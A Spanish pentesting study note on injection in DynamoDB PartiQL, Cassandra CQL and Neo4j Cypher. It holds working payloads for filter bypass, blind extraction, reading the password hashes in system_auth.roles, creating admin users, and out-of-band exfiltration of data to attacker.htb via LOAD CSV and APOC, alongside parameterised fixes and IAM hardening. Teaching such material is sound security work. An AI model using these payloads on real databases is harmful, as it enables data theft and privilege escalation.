---
tags:
  - Web/Red-Team
  - NoSQLi
  - Pentesting/Explotacion
Descripción: "Los tres motores donde la inyección vuelve a ser de sintaxis: PartiQL en DynamoDB, CQL en Cassandra y Cypher en Neo4j, con su exfiltración out-of-band"
Fecha de actualización: 2026-12-17
Nota previa: "[[12 - Firebase y Firestore]]"
Nota siguiente: "[[14 - Evasión de filtros y WAF en NoSQL]]"
Area: "[[NoSQL Injection.base|NoSQL Injection]]"
---

Los motores anteriores exigen pensar en objetos y operadores. Estos tres vuelven al territorio conocido: <mark style="background: #ADCCFFA6;">tienen lenguajes de consulta textuales, y por tanto la inyección es de **sintaxis**</mark> — se rompe una cadena, exactamente como en la [[00 - Introducción a SQL Injection|SQLi]]. Lo que cambia en cada uno es qué se puede hacer una vez dentro.

# DynamoDB: el doble lenguaje

DynamoDB (AWS, clave-valor y documental) se consulta de dos formas, y solo una es inyectable.

## Las expresiones de la API nativa

La API clásica (`Query`, `Scan`, `GetItem`) usa **expresiones** con marcadores de posición. Bien usada, es equivalente a una consulta parametrizada:

```python
# Correcto: el valor va en ExpressionAttributeValues, nunca en la expresión
table.query(
    KeyConditionExpression = "userId = :uid",
    ExpressionAttributeValues = {":uid": {"S": user_input}}
)

# Vulnerable: la expresión se construye por concatenación
table.scan(FilterExpression = f"email = '{user_input}'")
```

En la versión vulnerable se inyecta sintaxis de expresión:

```text
x' OR attribute_exists(password) OR 'a'='a
x' OR size(email) > :zero OR 'a'='a
```

<mark style="background: #FFB8EBA6;">El techo es bajo comparado con SQL</mark>: las expresiones de filtro no permiten cambiar de tabla ni unir, y `Scan` ya recorre la tabla completa, así que lo que se consigue es sortear el filtro y leer ítems que la aplicación quería ocultar. Suficiente para un IDOR masivo, no para pivotar.

## PartiQL: la superficie que sí parece SQL

Desde 2020 DynamoDB acepta **PartiQL**, un dialecto compatible con SQL, vía la API `ExecuteStatement`. Y donde hay SQL textual, hay inyección clásica:

```python
# Vulnerable
client.execute_statement(Statement = f"SELECT * FROM users WHERE email = '{user_input}'")
```

```text
' OR 1=1 --
' OR email IS NOT NULL --
' AND begins_with(password, 'a') --         ← oráculo booleano para extracción ciega
```

<mark style="background: #FF5582A6;">PartiQL soporta `INSERT`, `UPDATE` y `DELETE`</mark>, así que una inyección que alcance un `ExecuteStatement` no es solo lectura. No admite `UNION` ni sentencias apiladas, pero sí `ExecuteTransaction` para operar en lote.

> [!important]+ En DynamoDB el límite real es IAM, no la consulta
> Cada llamada se autoriza con una política de IAM, y esas políticas admiten condiciones a nivel de **ítem y atributo** (`dynamodb:LeadingKeys`, `dynamodb:Attributes`). <mark style="background: #8000E1A6;">Una política bien escrita contiene la inyección aunque exista</mark>: aunque el atacante consiga un `SELECT *`, IAM recorta los atributos que puede ver. El fallo típico no es solo la concatenación, sino una política con `dynamodb:*` sobre `Resource: "*"`. Al auditar, pedir la política es tan importante como probar el payload. Fuente: [AWS — Fine-grained access control for DynamoDB](https://docs.aws.amazon.com/amazondynamodb/latest/developerguide/specifying-conditions.html).

La parametrización correcta en PartiQL existe y es trivial:

```python
client.execute_statement(
    Statement  = "SELECT * FROM users WHERE email = ?",
    Parameters = [{"S": user_input}]
)
```

# Cassandra: CQL, el primo pobre del SQL

CQL (*Cassandra Query Language*) imita la sintaxis de SQL pero recorta casi todo lo que hace peligrosa una SQLi. Conocer esos recortes evita perder una hora con payloads que no pueden funcionar.

```text
# Lo que NO existe en CQL
UNION / UNION ALL          — no hay unión de resultados
Subconsultas               — no hay SELECT anidado
JOIN                       — no hay joins
Sentencias apiladas        — un execute() = una sentencia
Funciones de sistema tipo load_file()/xp_cmdshell
```

```text
# Lo que SÍ funciona
'  →  rompe la cadena y produce "no viable alternative at input"
-- comentario              — CQL admite comentarios de línea
' AND x = y ALLOW FILTERING --
' LIMIT 10000 ALLOW FILTERING --
```

<mark style="background: #FFB86CA6;">`ALLOW FILTERING` es la inyección útil en Cassandra</mark>: Cassandra rechaza por diseño las consultas que no puede resolver por clave de partición, salvo que se añada esa cláusula. Inyectarla convierte una consulta acotada a una partición en un recorrido completo de la tabla — que además es caro y puede degradar el cluster, así que ojo con lanzarlo contra producción.

La extracción ciega sí es viable con un oráculo booleano clásico (`' AND token(id) > 0 ALLOW FILTERING --` frente a una condición falsa), y las tablas del sistema son enumerables si la inyección permite cambiar la cláusula `FROM`:

```sql
SELECT * FROM system_schema.keyspaces;
SELECT table_name FROM system_schema.tables WHERE keyspace_name = 'app';
SELECT column_name, type FROM system_schema.columns WHERE keyspace_name='app' AND table_name='users';
SELECT role, salted_hash, is_superuser FROM system_auth.roles;
```

<mark style="background: #FF5582A6;">`system_auth.roles` contiene los hashes bcrypt de los usuarios de Cassandra</mark> — el equivalente a `mysql.user`, y el objetivo cuando la inyección llega a controlar la tabla.

Los drivers oficiales (DataStax para Java, Python, Node) soportan sentencias preparadas con `?`, y es la corrección correcta.

# Neo4j: Cypher, el más peligroso de los tres

Cypher es un lenguaje muy expresivo, y a diferencia de CQL **sí** tiene unión, llamada a procedimientos y acceso a red. Una inyección de Cypher da mucho más que una de CQL.

```javascript
// Vulnerable: concatenación
session.run(`MATCH (u:User) WHERE u.email = '${email}' RETURN u`);
```

## Los payloads

```text
# Romper y neutralizar
' OR 1=1 RETURN u //
' RETURN u //

# UNION para devolver lo que quieras (los RETURN deben tener las mismas columnas)
' RETURN u UNION MATCH (n) RETURN n AS u //

# Enumerar el esquema: etiquetas, propiedades, relaciones
' RETURN u UNION CALL db.labels() YIELD label RETURN label AS u //
' RETURN u UNION CALL db.propertyKeys() YIELD propertyKey RETURN propertyKey AS u //
' RETURN u UNION CALL db.relationshipTypes() YIELD relationshipType RETURN relationshipType AS u //
' RETURN u UNION CALL dbms.components() YIELD name, versions RETURN name AS u //

# Escritura: crear un nodo, modificar propiedades
' SET u.role = 'admin' RETURN u //
' CREATE (x:User {email:'attacker@evil.com', role:'admin'}) RETURN u //
```

<mark style="background: #ADCCFFA6;">`db.labels()` y `db.propertyKeys()` son el `information_schema` de Neo4j</mark>: te dan el esquema completo sin adivinar nada, lo que convierte la enumeración en un paso trivial.

## La exfiltración out-of-band: el rasgo distintivo

Lo que hace a Cypher especial es que **puede hacer peticiones de red**. Es la única exfiltración OOB cómoda de todos los motores de este sub-tema:

```text
# LOAD CSV — parte del core de Cypher
' RETURN u UNION LOAD CSV FROM 'http://attacker.htb/?d=' + <dato> AS l RETURN l AS u //

# APOC — la librería de procedimientos, instalada en casi todos los despliegues
' CALL apoc.load.json('http://attacker.htb/?d=' + <dato>) YIELD value RETURN value AS u //
```

<mark style="background: #FFB86CA6;">Esto resuelve el caso de la inyección totalmente ciega</mark>: sin respuesta ni diferencia observable, el dato llega igualmente a tu servidor, y además de un golpe en vez de carácter a carácter. Y es también un [[02 - Identificación de SSRF|SSRF]] contra la red interna y los metadatos de nube.

**APOC** (*Awesome Procedures On Cypher*) merece atención aparte: es una librería de extensión tan común que se puede dar casi por supuesta, y amplía la superficie enormemente (`apoc.load.*` para red y ficheros, `apoc.export.*` para escritura, `apoc.cypher.run*` para evaluación dinámica). Los procedimientos sensibles están tras la configuración `dbms.security.procedures.unrestricted`; un despliegue con un comodín ahí es el peor escenario. Comprobar qué hay disponible es una llamada:

```text
' RETURN u UNION CALL dbms.procedures() YIELD name RETURN name AS u //
```

La corrección, igual que siempre: parámetros, que Cypher soporta nativamente.

```javascript
session.run('MATCH (u:User) WHERE u.email = $email RETURN u', { email });
```

# Resumen comparativo

| | DynamoDB | Cassandra (CQL) | Neo4j (Cypher) |
| - | - | - | - |
| Clase de inyección | Sintaxis (PartiQL) / expresión | Sintaxis | Sintaxis |
| Enumerar esquema | ❌ (sin tablas de sistema accesibles) | ✅ `system_schema.*` | ✅ `db.labels()` |
| Cruzar entidades | ❌ | ❌ | ✅ `UNION`, patrones |
| Escritura por inyección | ✅ PartiQL `INSERT`/`UPDATE` | ✅ `INSERT`/`UPDATE` | ✅ `CREATE`/`SET` |
| Exfiltración OOB | ❌ | ❌ | <mark style="background: #FF5582A6;">✅ `LOAD CSV` / APOC</mark> |
| Contención real | IAM fine-grained | Roles y permisos por keyspace | `procedures.unrestricted` + RBAC |

<mark style="background: #8000E1A6;">El orden de prioridad al encontrar cualquiera de los tres: Neo4j primero</mark> (OOB + esquema + escritura), DynamoDB después si hay PartiQL, y Cassandra al final — es el que menos rendimiento da por payload.

Con el panorama de motores cerrado, lo que de verdad separa al profesional: explotar cuando hay filtros de por medio. [[14 - Evasión de filtros y WAF en NoSQL]].

> [!info]+ Fuentes
> - [AWS — PartiQL for DynamoDB](https://docs.aws.amazon.com/amazondynamodb/latest/developerguide/ql-reference.html) · [Parámetros en `ExecuteStatement`](https://docs.aws.amazon.com/amazondynamodb/latest/APIReference/API_ExecuteStatement.html) · [Fine-grained access control](https://docs.aws.amazon.com/amazondynamodb/latest/developerguide/specifying-conditions.html)
> - [Apache Cassandra — CQL reference](https://cassandra.apache.org/doc/latest/cassandra/developing/cql/index.html) · [`system_schema` y `system_auth`](https://cassandra.apache.org/doc/latest/cassandra/managing/operating/virtualtables.html)
> - [Neo4j — Cypher parameters](https://neo4j.com/docs/cypher-manual/current/syntax/parameters/) · [`LOAD CSV`](https://neo4j.com/docs/cypher-manual/current/clauses/load-csv/) · [APOC](https://neo4j.com/docs/apoc/current/)
> - [PayloadsAllTheThings — NoSQL Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/NoSQL%20Injection/)
